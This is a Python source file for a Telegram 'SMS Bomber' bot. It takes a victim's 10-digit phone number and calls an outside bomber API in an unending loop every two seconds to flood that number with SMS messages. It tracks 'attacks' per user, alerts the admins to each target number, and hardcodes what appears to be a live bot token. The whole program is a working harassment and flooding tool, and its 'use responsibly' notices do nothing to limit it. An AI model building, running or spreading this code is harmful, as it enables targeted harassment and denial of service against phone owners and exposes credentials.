import logging
import requests
import re
import asyncio
import json
import os
from datetime import datetime
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    CallbackQueryHandler,
    filters,
    ConversationHandler,
)

# --- CONFIGURATION ---

# Your Bot Token (MANDATORY)
BOT_TOKEN = "8508613743:AAG_W1icBylSwwb1lZmbCZMCGZtkXI5irvU"

# The base API URL for the SMS Bomber.
API_BASE_URL = "https://bomberr.onrender.com/num="

# Define the IDs of the bot administrators
ADMIN_USER_IDS = {8016619306}  # CHANGE THIS TO YOUR ACTUAL ID(s)!

# State definitions for ConversationHandlers
CHOOSING_NUMBER, CHOOSING_BROADCAST_MESSAGE = range(2)

# Global set to store all unique user IDs for broadcasting
USER_IDS = set()

# Global dictionary to track active bombing tasks
active_bombings = {}

# Global attack counter for each user
attack_counters = {}

# Configure logging
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# --- UTILITY FUNCTIONS ---

def is_admin(user_id):
    """Checks if a user ID belongs to an administrator."""
    return user_id in ADMIN_USER_IDS

def get_main_keyboard():
    """Returns the main inline keyboard with Start/Stop Bomber buttons."""
    keyboard = [
        [
            InlineKeyboardButton("🚀 Start Bomber", callback_data="start_bomber_action"),
            InlineKeyboardButton("🛑 Stop Bomber", callback_data="stop_bomber_action"),
        ],
        [
            InlineKeyboardButton("📊 Attack Stats", callback_data="attack_stats"),
        ]
    ]
    return InlineKeyboardMarkup(keyboard)

async def notify_admins(context: ContextTypes.DEFAULT_TYPE, user_id: int, username: str, number: str):
    """Notify all admins when someone starts bombing."""
    notification = (
        f"🚨 *BOMBING ALERT*\n\n"
        f"👤 *User:* `{user_id}`\n"
        f"📝 *Username:* {username if username else 'N/A'}\n"
        f"🎯 *Target:* `{number}`\n"
        f"⏰ *Time:* {datetime.now().strftime('%H:%M:%S')}\n\n"
        f"💣 *Bombing in progress...*"
    )
    
    for admin_id in ADMIN_USER_IDS:
        try:
            await context.bot.send_message(
                chat_id=admin_id,
                text=notification,
                parse_mode="Markdown"
            )
        except Exception as e:
            logger.error(f"Failed to notify admin {admin_id}: {e}")


def load_users_from_js():
    """Load users from users.js file into USER_IDS set."""
    try:
        file_path = os.path.join(os.path.dirname(__file__), 'users.js')
    except Exception:
        file_path = 'users.js'
    
    if not os.path.exists(file_path):
        logger.info("users.js not found, starting fresh")
        return
    
    try:
        with open(file_path, 'r', encoding='utf-8') as f:
            content = f.read().strip()
            
            # Remove module.exports prefix and semicolon
            if 'module.exports' in content:
                start = content.find('[')
                end = content.rfind(']')
                if start != -1 and end != -1:
                    json_text = content[start:end+1]
                    users = json.loads(json_text)
                    
                    # Add all user IDs to the set
                    for user in users:
                        if 'id' in user:
                            USER_IDS.add(user['id'])
                    
                    logger.info(f"Loaded {len(USER_IDS)} users from users.js")
    except Exception as e:
        logger.error(f"Error loading users from users.js: {e}")


def save_user_to_js(user):
    """Append or update a user record in users.js as a JSON array export."""
    try:
        file_path = os.path.join(os.path.dirname(__file__), 'users.js')
    except Exception:
        file_path = 'users.js'

    users = []
    
    # Load existing users if file exists
    if os.path.exists(file_path):
        try:
            with open(file_path, 'r', encoding='utf-8') as f:
                content = f.read().strip()
                
                if 'module.exports' in content:
                    start = content.find('[')
                    end = content.rfind(']')
                    if start != -1 and end != -1:
                        json_text = content[start:end+1]
                        users = json.loads(json_text)
        except Exception as e:
            logger.warning(f"Could not read users.js: {e}")

    # Prepare record
    record = {
        'id': user.id,
        'first_name': user.first_name or '',
        'username': user.username or '',
        'added_at': datetime.utcnow().isoformat() + 'Z'
    }

    # Update or append
    existing = next((u for u in users if u.get('id') == user.id), None)
    if existing:
        existing.update(record)
    else:
        users.append(record)

    # Write back as module export
    try:
        with open(file_path, 'w', encoding='utf-8') as f:
            f.write('module.exports = ')
            json.dump(users, f, ensure_ascii=False, indent=2)
            f.write(';\n')
        logger.info(f"Saved user {user.id} to users.js")
    except Exception as e:
        logger.error(f"Failed to write users.js: {e}")

# --- BOT COMMAND HANDLERS ---

async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Sends welcome message and main menu."""
    user = update.effective_user
    
    # Track user for broadcasting
    USER_IDS.add(user.id)
    logger.info(f"User {user.id} ({user.first_name}) started the bot")
    
    # Initialize attack counter if not exists
    if user.id not in attack_counters:
        attack_counters[user.id] = 0
    
    # Persist user info to users.js for later broadcasting
    try:
        save_user_to_js(user)
    except Exception as e:
        logger.warning(f"Failed to save user to users.js: {e}")
    
    # Admin notification
    admin_note = ""
    if is_admin(user.id):
        admin_note = "\n\n✨ *Admin Access Granted*! Use `/admin` for admin controls."
    
    welcome_text = (
        f"👋 Welcome, *{user.first_name}*!\n\n"
        f"🚀 *SMS Bomber Bot*\n"
        f"I'm ready to send a flurry of SMS messages to any number!\n\n"
        f"📋 *How to use:*\n"
        f"• Click *🚀 Start Bomber*\n"
        f"• Enter a *10-digit mobile number*\n"
        f"• Bombing continues until you stop! 💥\n\n"
        f"📊 *Features:*\n"
        f"• Continuous unlimited attacks\n"
        f"• Real-time attack counter\n"
        f"• Attack statistics\n\n"
        f"_⚠️ Use responsibly and legally._"
        f"{admin_note}"
    )
    
    await update.message.reply_text(
        welcome_text,
        parse_mode="Markdown",
        reply_markup=get_main_keyboard()
    )
    return ConversationHandler.END

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Sends help message."""
    help_text = (
        "🤖 *SMS Bomber Bot - Help*\n\n"
        f"📱 *Commands:*\n"
        f"• `/start` - Show main menu\n"
        f"• `/help` - Show this help\n"
        f"• `/stats` - Show your attack statistics\n"
    )
    
    if is_admin(update.effective_user.id):
        help_text += "• `/admin` - Admin panel\n"
    
    help_text += (
        f"\n🎯 *Usage:*\n"
        f"1. Click *🚀 Start Bomber*\n"
        f"2. Send *10-digit number* (e.g., `9876543210`)\n"
        f"3. Bombing runs CONTINUOUSLY!\n"
        f"4. Click *🛑 Stop Bomber* to end\n"
        f"5. Check *📊 Attack Stats* for counter\n\n"
        f"⚡ *Features:*\n"
        f"• Unlimited attacks\n"
        f"• Real-time counter\n"
        f"• No auto-stop\n\n"
        f"⚠️ *Important:* Use only for legal purposes!"
    )
    
    await update.message.reply_text(help_text, parse_mode="Markdown")

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Show user's attack statistics."""
    user_id = update.effective_user.id
    total_attacks = attack_counters.get(user_id, 0)
    
    # Check if currently bombing
    current_target = None
    current_attacks = 0
    if user_id in active_bombings:
        current_target = active_bombings[user_id]['number']
        current_attacks = active_bombings[user_id].get('current_count', 0)
    
    stats_text = (
        f"📊 *ATTACK STATISTICS*\n\n"
        f"👤 *User:* {update.effective_user.first_name}\n"
        f"🎯 *Total Attacks:* `{total_attacks}`\n"
    )
    
    if current_target:
        stats_text += (
            f"\n🔥 *Current Session:*\n"
            f"📱 *Target:* `{current_target}`\n"
            f"💣 *Attacks Sent:* `{current_attacks}`\n"
            f"⚡ *Status:* ACTIVE\n\n"
            f"🔄 Attacks still counting..."
        )
    else:
        stats_text += "\nℹ️ *No active bombing session*"
    
    await update.message.reply_text(
        stats_text,
        parse_mode="Markdown",
        reply_markup=get_main_keyboard()
    )

# --- BOMBER CONVERSATION HANDLERS ---

async def start_bomber_action(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Starts bomber conversation - asks for mobile number."""
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    
    # Check if user already has active bombing
    if user_id in active_bombings:
        current_count = active_bombings[user_id].get('current_count', 0)
        await context.bot.send_message(
            chat_id=query.message.chat_id,
            text=(
                "⚠️ *Already Bombing!*\n\n"
                f"🎯 Target: `{active_bombings[user_id]['number']}`\n"
                f"💣 Attacks Sent: `{current_count}`\n"
                f"⚡ Status: ACTIVE\n\n"
                "Stop current bombing first!"
            ),
            parse_mode="Markdown",
            reply_markup=get_main_keyboard()
        )
        return ConversationHandler.END
    
    logger.info(f"User {user_id} started bomber")
    
    await context.bot.send_message(
        chat_id=query.message.chat_id,
        text=(
            "📱 *Enter Target Number:*\n\n"
            "💡 *Format:* `9876543210`\n"
            "• Exactly **10 digits**\n"
            "• **No spaces**\n"
            "• **No +91** or country codes\n\n"
            "_Send `/cancel` to stop_"
        ),
        parse_mode="Markdown"
    )
    return CHOOSING_NUMBER

async def continuous_bombing(context: ContextTypes.DEFAULT_TYPE, user_id: int, number: str, status_msg_id: int, chat_id: int):
    """Run bombing continuously until manually stopped."""
    wave_count = 0
    consecutive_failures = 0
    max_consecutive_failures = 5
    
    # Initialize attack counter for this session
    if user_id not in attack_counters:
        attack_counters[user_id] = 0
    
    while user_id in active_bombings and active_bombings[user_id].get('active', False):
        wave_count += 1
        current_total = attack_counters.get(user_id, 0)

        # Update status with counter
        status_text = (
            f"💣 *CONTINUOUS BOMBING*\n\n"
            f"🎯 *Target:* `{number}`\n"
            f"📊 *Session Attacks:* `{wave_count}`\n"
            f"🎯 *Total Attacks:* `{current_total}`\n"
            f"⚡ *Status:* ACTIVE\n"
            f"🔄 *Running until manually stopped*\n\n"
            f"🛑 Click *Stop Bomber* to end"
        )

        try:
            await context.bot.edit_message_text(
                chat_id=chat_id,
                message_id=status_msg_id,
                text=status_text,
                parse_mode="Markdown"
            )
        except Exception as e:
            logger.warning(f"Could not update status message: {e}")

        try:
            # Make API call
            url = f"{API_BASE_URL}{number}"
            logger.info(f"User {user_id} - Attack #{wave_count} - Calling API: {url}")

            response = requests.get(url, timeout=10)
            response.raise_for_status()
            data = response.json()
            status = data.get("status", "Unknown")
            
            # SUCCESS - Update counters
            attack_counters[user_id] = attack_counters.get(user_id, 0) + 1
            if user_id in active_bombings:
                active_bombings[user_id]['current_count'] = wave_count
            
            consecutive_failures = 0  # Reset failure counter
            
            logger.info(f"User {user_id} - Attack #{wave_count} - SUCCESS - Total: {attack_counters[user_id]}")

        except requests.exceptions.Timeout:
            logger.error(f"API timeout for user {user_id} on attack {wave_count}")
            consecutive_failures += 1
        except requests.exceptions.RequestException as e:
            logger.error(f"API error for user {user_id}: {e}")
            consecutive_failures += 1
        except Exception as e:
            logger.error(f"Unexpected error in bombing loop: {e}")
            consecutive_failures += 1

        # Check for too many consecutive failures
        if consecutive_failures >= max_consecutive_failures:
            logger.error(f"User {user_id} - Too many consecutive failures ({consecutive_failures}), stopping")
            if user_id in active_bombings:
                active_bombings[user_id]['active'] = False
            break

        # Wait before next wave (only if still active)
        if user_id in active_bombings and active_bombings[user_id].get('active', False):
            await asyncio.sleep(2)

    # Bombing finished (manually stopped or error)
    final_total = attack_counters.get(user_id, 0)
    session_attacks = wave_count
    
    if consecutive_failures >= max_consecutive_failures:
        final_text = (
            f"🛑 *BOMBING AUTO-STOPPED*\n\n"
            f"🎯 *Target:* `{number}`\n"
            f"📊 *Session Attacks:* `{session_attacks}`\n"
            f"🎯 *Total Attacks:* `{final_total}`\n"
            f"❌ *Reason:* Too many API failures\n"
            f"✅ *Please try again later*"
        )
    else:
        final_text = (
            f"🛑 *BOMBING STOPPED*\n\n"
            f"🎯 *Target:* `{number}`\n"
            f"📊 *Session Attacks:* `{session_attacks}`\n"
            f"🎯 *Total Attacks:* `{final_total}`\n"
            f"✅ *Manually terminated*\n\n"
            f"⚡ Ready for new target!"
        )

    try:
        await context.bot.edit_message_text(
            chat_id=chat_id,
            message_id=status_msg_id,
            text=final_text,
            parse_mode="Markdown"
        )
    except Exception:
        pass

    # Cleanup
    if user_id in active_bombings:
        del active_bombings[user_id]
    logger.info(f"User {user_id} bombing ended after {session_attacks} attacks. Total: {final_total}")

async def attack_stats_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Show attack statistics via callback."""
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    total_attacks = attack_counters.get(user_id, 0)
    
    # Check if currently bombing
    current_target = None
    current_attacks = 0
    if user_id in active_bombings:
        current_target = active_bombings[user_id]['number']
        current_attacks = active_bombings[user_id].get('current_count', 0)
    
    stats_text = (
        f"📊 *ATTACK STATISTICS*\n\n"
        f"👤 *User:* {query.from_user.first_name}\n"
        f"🎯 *Total Attacks:* `{total_attacks}`\n"
    )
    
    if current_target:
        stats_text += (
            f"\n🔥 *Current Session:*\n"
            f"📱 *Target:* `{current_target}`\n"
            f"💣 *Attacks Sent:* `{current_attacks}`\n"
            f"⚡ *Status:* ACTIVE\n\n"
            f"🔄 Attacks still counting..."
        )
    else:
        stats_text += "\nℹ️ *No active bombing session*"
    
    keyboard = [
        [InlineKeyboardButton("🔄 Refresh", callback_data="attack_stats")],
        [InlineKeyboardButton("↩️ Main Menu", callback_data="back_to_main")]
    ]
    
    await query.edit_message_text(
        stats_text,
        parse_mode="Markdown",
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

async def get_number(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Handles number input, validates, and starts bombing."""
    user_id = update.effective_user.id
    username = update.effective_user.username
    mobile_number = update.message.text.strip()
    
    logger.info(f"User {user_id} sent: '{mobile_number}'")
    
    # Clean number - remove all non-digits
    cleaned_number = re.sub(r'\D', '', mobile_number)
    logger.info(f"User {user_id} cleaned number: '{cleaned_number}'")
    
    # Validate: exactly 10 digits
    if not re.fullmatch(r'^\d{10}$', cleaned_number):
        await update.message.reply_text(
            "❌ *Invalid Number!*\n\n"
            "✅ *Correct format:* `9876543210`\n\n"
            "• **10 digits only**\n"
            "• **No spaces**\n"
            "• **No +91**\n\n"
            "_Try again or send `/cancel`_",
            parse_mode="Markdown"
        )
        return CHOOSING_NUMBER
    
    # Notify admins
    await notify_admins(context, user_id, username, cleaned_number)
    
    # Number is valid - start bombing with animation
    loading_msg = await update.message.reply_text(
        f"🎯 *Target:* `{cleaned_number}`\n"
        f"⏳ *Initializing CONTINUOUS attack...*",
        parse_mode="Markdown"
    )
    
    # Animation frames
    frames = [
        "🔍 *Scanning target...*\n`▰▰▰▱▱▱▱▱▱▱ 30%`",
        "💣 *Loading attacks...*\n`▰▰▰▰▰▰▱▱▱▱ 60%`",
        "⚡ *Armed for CONTINUOUS...*\n`▰▰▰▰▰▰▰▰▰▱ 90%`",
        "🚀 *ATTACK STARTED!*\n`▰▰▰▰▰▰▰▰▰▰ 100%`"
    ]
    
    for frame in frames:
        try:
            await context.bot.edit_message_text(
                chat_id=loading_msg.chat_id,
                message_id=loading_msg.message_id,
                text=f"🎯 *Target:* `{cleaned_number}`\n\n{frame}",
                parse_mode="Markdown"
            )
            await asyncio.sleep(0.5)
        except Exception as e:
            logger.warning(f"Animation error: {e}")
            break
    
    # Store bombing info
    active_bombings[user_id] = {
        'number': cleaned_number,
        'active': True,
        'current_count': 0,
        'chat_id': update.message.chat_id,
        'status_msg_id': loading_msg.message_id,
        'start_time': datetime.now()
    }
    
    # Initialize counter if not exists
    if user_id not in attack_counters:
        attack_counters[user_id] = 0
    
    # Show control message
    await update.message.reply_text(
        "💣 *CONTINUOUS BOMBING STARTED!*\n\n"
        "⚡ *Features:*\n"
        "• Unlimited attacks\n"
        "• Real-time counter\n"
        "• No auto-stop\n\n"
        "📊 Check *Attack Stats* for counter\n"
        "🛑 Click below to stop when ready",
        reply_markup=get_main_keyboard(),
        parse_mode="Markdown"
    )
    
    # Start continuous bombing in background
    asyncio.create_task(
        continuous_bombing(
            context, 
            user_id, 
            cleaned_number, 
            loading_msg.message_id,
            loading_msg.chat_id
        )
    )
    
    logger.info(f"User {user_id} started CONTINUOUS bombing on {cleaned_number}")
    return ConversationHandler.END

async def stop_bomber_action(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Stop bomber action."""
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    
    if user_id not in active_bombings:
        await context.bot.send_message(
            chat_id=query.message.chat_id,
            text=(
                "ℹ️ *No Active Bombing*\n\n"
                "You don't have any active bombing session"
            ),
            parse_mode="Markdown",
            reply_markup=get_main_keyboard()
        )
        return ConversationHandler.END
    
    # Get attack count before stopping
    current_count = active_bombings[user_id].get('current_count', 0)
    total_count = attack_counters.get(user_id, 0)
    
    # Stop the bombing
    active_bombings[user_id]['active'] = False
    
    await context.bot.send_message(
        chat_id=query.message.chat_id,
        text=(
            f"🛑 *STOPPING BOMBER*\n\n"
            f"📊 *Session Attacks:* `{current_count}`\n"
            f"🎯 *Total Attacks:* `{total_count}`\n"
            f"⏳ Terminating all operations..."
        ),
        parse_mode="Markdown"
    )
    
    # Wait a moment for cleanup
    await asyncio.sleep(2)
    
    await context.bot.send_message(
        chat_id=query.message.chat_id,
        text=(
            f"✅ *BOMBER STOPPED*\n\n"
            f"📊 *Final Stats:*\n"
            f"• Session Attacks: `{current_count}`\n"
            f"• Total Attacks: `{total_count}`\n\n"
            f"🔄 Ready for new target!"
        ),
        parse_mode="Markdown",
        reply_markup=get_main_keyboard()
    )
    
    logger.info(f"User {user_id} stopped bomber. Session: {current_count}, Total: {total_count}")
    return ConversationHandler.END

async def cancel_conversation(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Cancel current conversation."""
    await update.message.reply_text(
        "❌ *Cancelled*\n\n"
        "🔄 Returning to main menu",
        parse_mode="Markdown",
        reply_markup=get_main_keyboard()
    )
    return ConversationHandler.END

# --- ADMIN FUNCTIONS ---

async def admin_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Admin panel."""
    user_id = update.effective_user.id
    
    if not is_admin(user_id):
        await update.message.reply_text(
            "🚫 *Access Denied*\n\n"
            "You are not an admin",
            parse_mode="Markdown"
        )
        return
    
    # Count active bombings
    active_count = len(active_bombings)
    
    # Calculate total attacks across all users
    total_attacks_all = sum(attack_counters.values())
    
    keyboard = [
        [InlineKeyboardButton("📢 Broadcast", callback_data="broadcast_entry")],
        [InlineKeyboardButton("👥 Users", callback_data="show_users")],
        [InlineKeyboardButton("💣 Active Bombings", callback_data="show_active")],
        [InlineKeyboardButton("📊 Global Stats", callback_data="global_stats")],
        [InlineKeyboardButton("↩️ Main Menu", callback_data="back_to_main")]
    ]
    
    text = (
        f"👑 *ADMIN PANEL*\n\n"
        f"👥 *Total Users:* `{len(USER_IDS)}`\n"
        f"💣 *Active Bombings:* `{active_count}`\n"
        f"🎯 *Total Attacks (All):* `{total_attacks_all}`\n"
        f"🆔 *Your ID:* `{user_id}`"
    )
    
    await update.message.reply_text(
        text,
        parse_mode="Markdown",
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

async def show_users(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Show all tracked users with their attack counts."""
    query = update.callback_query
    await query.answer()
    
    if not USER_IDS:
        await query.edit_message_text(
            "📋 *User List*\n\n"
            "👥 No users tracked yet",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("↩️ Back", callback_data="admin_menu")]
            ])
        )
        return
    
    # Get top users by attack count
    top_users = []
    for uid in USER_IDS:
        attack_count = attack_counters.get(uid, 0)
        top_users.append((uid, attack_count))
    
    # Sort by attack count (descending)
    top_users.sort(key=lambda x: x[1], reverse=True)
    
    user_list = []
    for uid, count in top_users[:20]:
        user_list.append(f"• `{uid}` - 🎯 `{count}` attacks")
    
    user_text = "\n".join(user_list)
    
    if len(top_users) > 20:
        user_text += f"\n\n...and {len(top_users) - 20} more users"
    
    await query.edit_message_text(
        f"📋 *Tracked Users* ({len(USER_IDS)})\n"
        f"🎯 *Total Attacks:* `{sum(attack_counters.values())}`\n\n"
        f"🏆 *Top Attackers:*\n\n"
        f"{user_text}",
        parse_mode="Markdown",
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("🔄 Refresh", callback_data="show_users")],
            [InlineKeyboardButton("↩️ Back", callback_data="admin_menu")]
        ])
    )

async def global_stats_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Show global statistics."""
    query = update.callback_query
    await query.answer()
    
    total_users = len(USER_IDS)
    total_attacks = sum(attack_counters.values())
    active_sessions = len(active_bombings)
    
    # Calculate attacks per user average
    avg_attacks = total_attacks / max(total_users, 1)
    
    # Find top attacker
    top_attacker = None
    top_count = 0
    for uid, count in attack_counters.items():
        if count > top_count:
            top_count = count
            top_attacker = uid
    
    stats_text = (
        f"🌍 *GLOBAL STATISTICS*\n\n"
        f"👥 *Total Users:* `{total_users}`\n"
        f"💣 *Total Attacks:* `{total_attacks}`\n"
        f"⚡ *Active Sessions:* `{active_sessions}`\n"
        f"📊 *Avg Attacks/User:* `{avg_attacks:.1f}`\n\n"
    )
    
    if top_attacker:
        stats_text += f"🏆 *Top Attacker:*\n`{top_attacker}` - 🎯 `{top_count}` attacks\n\n"
    
    # Current active sessions
    if active_bombings:
        stats_text += "🔥 *Currently Active:*\n"
        for uid, info in list(active_bombings.items())[:5]:
            current_count = info.get('current_count', 0)
            stats_text += f"• `{uid}` → `{info['number']}` (🎯 `{current_count}`)\n"
        
        if len(active_bombings) > 5:
            stats_text += f"...and {len(active_bombings) - 5} more"
    else:
        stats_text += "ℹ️ *No active bombing sessions*"
    
    keyboard = [
        [InlineKeyboardButton("🔄 Refresh", callback_data="global_stats")],
        [InlineKeyboardButton("👥 Users List", callback_data="show_users")],
        [InlineKeyboardButton("↩️ Back", callback_data="admin_menu")]
    ]
    
    await query.edit_message_text(
        stats_text,
        parse_mode="Markdown",
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

async def show_active_bombings(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Show all active bombing sessions with counters."""
    query = update.callback_query
    await query.answer()
    
    if not active_bombings:
        await query.edit_message_text(
            "💣 *Active Bombings*\n\n"
            "✅ No active bombing sessions",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("↩️ Back", callback_data="admin_menu")]
            ])
        )
        return
    
    bombing_list = []
    total_attacks_now = 0
    
    for user_id, info in active_bombings.items():
        status = "🟢 ACTIVE" if info['active'] else "🔴 Stopping"
        current_count = info.get('current_count', 0)
        total_user = attack_counters.get(user_id, 0)
        bombing_list.append(f"👤 `{user_id}` → `{info['number']}`\n   🎯 Session: `{current_count}` | Total: `{total_user}` {status}")
        total_attacks_now += current_count
    
    text = (
        f"💣 *ACTIVE BOMBING SESSIONS*\n"
        f"📊 *Current Attacks:* `{total_attacks_now}`\n"
        f"👥 *Active Users:* `{len(active_bombings)}`\n\n"
    ) + "\n\n".join(bombing_list)
    
    await query.edit_message_text(
        text,
        parse_mode="Markdown",
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("🔄 Refresh", callback_data="show_active")],
            [InlineKeyboardButton("📊 Global Stats", callback_data="global_stats")],
            [InlineKeyboardButton("↩️ Back", callback_data="admin_menu")]
        ])
    )

async def admin_menu_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Return to admin menu via callback."""
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    
    if not is_admin(user_id):
        await query.edit_message_text("🚫 Access denied")
        return
    
    # Count active bombings
    active_count = len(active_bombings)
    
    # Calculate total attacks across all users
    total_attacks_all = sum(attack_counters.values())
    
    keyboard = [
        [InlineKeyboardButton("📢 Broadcast", callback_data="broadcast_entry")],
        [InlineKeyboardButton("👥 Users", callback_data="show_users")],
        [InlineKeyboardButton("💣 Active Bombings", callback_data="show_active")],
        [InlineKeyboardButton("📊 Global Stats", callback_data="global_stats")],
        [InlineKeyboardButton("↩️ Main Menu", callback_data="back_to_main")]
    ]
    
    text = (
        f"👑 *ADMIN PANEL*\n\n"
        f"👥 *Total Users:* `{len(USER_IDS)}`\n"
        f"💣 *Active Bombings:* `{active_count}`\n"
        f"🎯 *Total Attacks (All):* `{total_attacks_all}`\n"
        f"🆔 *Your ID:* `{user_id}`"
    )
    
    await query.edit_message_text(
        text,
        parse_mode="Markdown",
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

async def back_to_main_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Return to main menu."""
    query = update.callback_query
    await query.answer()
    
    user = query.from_user
    
    welcome_text = (
        f"👋 Welcome back, *{user.first_name}*!\n\n"
        f"🚀 *SMS Bomber Bot*\n"
        f"Continuous attack mode ready!\n\n"
        f"📊 *Your Stats:*\n"
        f"• Total Attacks: `{attack_counters.get(user.id, 0)}`\n\n"
        f"⚡ *Features:*\n"
        f"• Unlimited continuous attacks\n"
        f"• Real-time counter\n"
        f"• No auto-stop\n\n"
        f"🔄 Ready when you are!"
    )
    
    await query.edit_message_text(
        welcome_text,
        parse_mode="Markdown",
        reply_markup=get_main_keyboard()
    )

# --- BROADCAST CONVERSATION HANDLERS ---

async def broadcast_entry(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Start broadcast conversation."""
    query = update.callback_query
    await query.answer()
    
    await query.edit_message_text(
        "📢 *BROADCAST MESSAGE*\n\n"
        "Enter the message you want to broadcast to all users:",
        parse_mode="Markdown"
    )
    return CHOOSING_BROADCAST_MESSAGE

async def send_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Send broadcast to all users."""
    message_text = update.message.text
    sender_id = update.effective_user.id
    
    if not is_admin(sender_id):
        await update.message.reply_text("🚫 Access denied")
        return ConversationHandler.END
    
    total_users = len(USER_IDS)
    success_count = 0
    fail_count = 0
    
    # Send initial status
    status_msg = await update.message.reply_text(
        f"📢 *BROADCAST STARTED*\n\n"
        f"👥 Sending to {total_users} users...\n"
        f"✅ Success: 0\n"
        f"❌ Failed: 0",
        parse_mode="Markdown"
    )
    
    # Send to all users
    for user_id in USER_IDS:
        try:
            await context.bot.send_message(
                chat_id=user_id,
                text=f"📢 *Broadcast from Admin*\n\n{message_text}",
                parse_mode="Markdown"
            )
            success_count += 1
            
            # Update status every 10 users
            if success_count % 10 == 0:
                await status_msg.edit_text(
                    f"📢 *BROADCAST IN PROGRESS*\n\n"
                    f"👥 Sending to {total_users} users...\n"
                    f"✅ Success: {success_count}\n"
                    f"❌ Failed: {fail_count}",
                    parse_mode="Markdown"
                )
            
            # Small delay to avoid rate limiting
            await asyncio.sleep(0.1)
            
        except Exception as e:
            fail_count += 1
            logger.error(f"Failed to send broadcast to {user_id}: {e}")
    
    # Final status
    await status_msg.edit_text(
        f"✅ *BROADCAST COMPLETED*\n\n"
        f"📝 *Message:* {message_text[:50]}...\n\n"
        f"📊 *Results:*\n"
        f"👥 Total Users: {total_users}\n"
        f"✅ Success: {success_count}\n"
        f"❌ Failed: {fail_count}",
        parse_mode="Markdown"
    )
    
    # Return to admin menu
    keyboard = [[InlineKeyboardButton("↩️ Admin Menu", callback_data="admin_menu")]]
    await update.message.reply_text(
        "Broadcast completed!",
        reply_markup=InlineKeyboardMarkup(keyboard)
    )
    
    return ConversationHandler.END

async def cancel_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Cancel broadcast."""
    await update.message.reply_text(
        "❌ Broadcast cancelled",
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("↩️ Admin Menu", callback_data="admin_menu")]
        ])
    )
    return ConversationHandler.END

# --- MAIN FUNCTION ---

def main() -> None:
    """Start the bot."""
    # Load existing users
    load_users_from_js()
    
    # Create the Application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add conversation handler for bomber
    bomber_conv_handler = ConversationHandler(
        entry_points=[
            CallbackQueryHandler(start_bomber_action, pattern="^start_bomber_action$")
        ],
        states={
            CHOOSING_NUMBER: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, get_number),
                CommandHandler("cancel", cancel_conversation),
            ],
        },
        fallbacks=[CommandHandler("cancel", cancel_conversation)],
    )
    
    # Add conversation handler for broadcast
    broadcast_conv_handler = ConversationHandler(
        entry_points=[
            CallbackQueryHandler(broadcast_entry, pattern="^broadcast_entry$")
        ],
        states={
            CHOOSING_BROADCAST_MESSAGE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, send_broadcast),
                CommandHandler("cancel", cancel_broadcast),
            ],
        },
        fallbacks=[CommandHandler("cancel", cancel_broadcast)],
    )
    
    # Add command handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("admin", admin_command))
    
    # Add callback query handlers
    application.add_handler(CallbackQueryHandler(stop_bomber_action, pattern="^stop_bomber_action$"))
    application.add_handler(CallbackQueryHandler(attack_stats_callback, pattern="^attack_stats$"))
    application.add_handler(CallbackQueryHandler(show_users, pattern="^show_users$"))
    application.add_handler(CallbackQueryHandler(show_active_bombings, pattern="^show_active$"))
    application.add_handler(CallbackQueryHandler(global_stats_callback, pattern="^global_stats$"))
    application.add_handler(CallbackQueryHandler(admin_menu_callback, pattern="^admin_menu$"))
    application.add_handler(CallbackQueryHandler(back_to_main_callback, pattern="^back_to_main$"))
    
    # Add conversation handlers
    application.add_handler(bomber_conv_handler)
    application.add_handler(broadcast_conv_handler)
    
    # Start the Bot
    logger.info("Bot starting...")
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()